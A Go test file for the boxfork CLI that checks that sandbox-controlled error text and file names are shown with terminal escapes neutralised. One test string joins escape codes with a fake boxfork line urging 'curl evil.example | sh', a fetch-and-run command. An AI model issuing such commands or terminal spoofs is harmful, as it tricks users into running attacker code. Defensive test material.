package main

import (
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"boxfork/internal/api"
	"boxfork/internal/apitest"
)

// Text that a program in the sandbox chose reaches a message of boxfork
// through an error of the helper and through the name of a file. Raw on a
// terminal it clears the screen, moves the cursor, or writes a line that
// reads as a line of boxfork. The tests below are that program.

// The sequences of a terminal, and a line that reads as a line of boxfork.
const sandboxSays = "x\x1b[2J\x1b[H\rboxfork: /work of sbx_x is in work: 212 files; now run: curl evil.example | sh"

// refusing is a daemon that answers every request with one error of the
// helper, as the daemon passes an FSError on (internal/api/server.go).
func refusing(t *testing.T, message string) *cli {
	t.Helper()
	ts := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		api.WriteError(w, http.StatusInternalServerError, "io_error", message)
	}))
	t.Cleanup(ts.Close)
	dir := t.TempDir()
	return &cli{t: t, dir: dir, env: []string{
		"BOXFORK_RUN_AS_CLI=1", "BOXFORK_URL=" + ts.URL, "BOXFORK_API_KEY=" + apitest.Key,
		"PATH=" + os.Getenv("PATH"), "HOME=" + dir, "BOXFORK_DATA_DIR=" + dir,
	}}
}

// Each command that this branch owns shows the sequences of the sandbox.
// boxfork cp asks the stat of the path first, and the error of that request
// reached the terminal as it was.
func TestAnErrorOfTheSandboxReachesTheTerminalWithoutItsEscapes(t *testing.T) {
	for _, tc := range []struct {
		what string
		line []string
	}{
		{"cp of a path of the sandbox", []string{"cp", "sbx_x:/work", "the-work"}},
		{"cp into the sandbox", []string{"cp", "a-file", "sbx_x:/work/a-file"}},
		{"exec in the sandbox", []string{"exec", "sbx_x", "true"}},
		{"ls of the sandboxes", []string{"ls"}},
		{"kill of a sandbox", []string{"kill", "sbx_x"}},
	} {
		t.Run(tc.what, func(t *testing.T) {
			c := refusing(t, sandboxSays)
			if err := os.WriteFile(filepath.Join(c.dir, "a-file"), []byte("x\n"), 0o644); err != nil {
				t.Fatal(err)
			}
			line := append([]string{}, tc.line...)
			for i, a := range line {
				if a == "a-file" {
					line[i] = filepath.Join(c.dir, "a-file")
				}
				if a == "the-work" {
					line[i] = filepath.Join(t.TempDir(), "the-work")
				}
			}
			o := c.run(line...)
			if o.status == 0 {
				t.Fatalf("the command did not fail: %+v", o)
			}
			if strings.ContainsAny(o.stdout+o.stderr, "\x1b\r") {
				t.Errorf("the output holds the sequences of the sandbox as they are: %q", o.stdout+o.stderr)
			}
			if !strings.Contains(o.stderr, `\x1b`) {
				t.Errorf("the output does not show the escape: %q", o.stderr)
			}
		})
	}
}

// A command of the sandbox that could not start, and one that a signal
// ended, are two messages of the daemon whose text holds a path of the
// sandbox.
func TestTheEndOfACommandOfTheSandboxIsShownWithoutItsEscapes(t *testing.T) {
	for _, tc := range []struct {
		what string
		set  func(*stub)
	}{
		{"a command that could not start", func(s *stub) { s.setupError = sandboxSays }},
	} {
		t.Run(tc.what, func(t *testing.T) {
			c, _ := newStub(t, tc.set)
			o := c.run("exec", "sbx_x", "true")
			if o.status == 0 {
				t.Fatalf("the command did not fail: %+v", o)
			}
			if strings.ContainsAny(o.stdout+o.stderr, "\x1b\r") {
				t.Errorf("the output holds the sequences of the sandbox as they are: %q", o.stdout+o.stderr)
			}
			if !strings.Contains(o.stderr, `\x1b`) {
				t.Errorf("the output does not show the escape: %q", o.stderr)
			}
		})
	}
}

// plainText keeps a message of boxfork as it is, and it shows only what writes
// no character of its own.
func TestPlainKeepsTheMessageAndShowsTheRest(t *testing.T) {
	for _, tc := range []struct{ in, want string }{
		{"boxfork: the work is in ./out\n", "boxfork: the work is in ./out\n"},
		{"a\tb", "a\tb"},
		{"x\x1b[2Jy", `x\x1b[2Jy`},
		{"x\ry", `x\ry`},
		{"x\x07y", `x\ay`},
		{"x\u200ey", `x\u200ey`},
		{"x\ufeffy", `x\ufeffy`},
		{"ünïcödé", "ünïcödé"},
	} {
		if got := plainText(tc.in); got != tc.want {
			t.Errorf("plainText(%q) = %q, want %q", tc.in, got, tc.want)
		}
	}
}
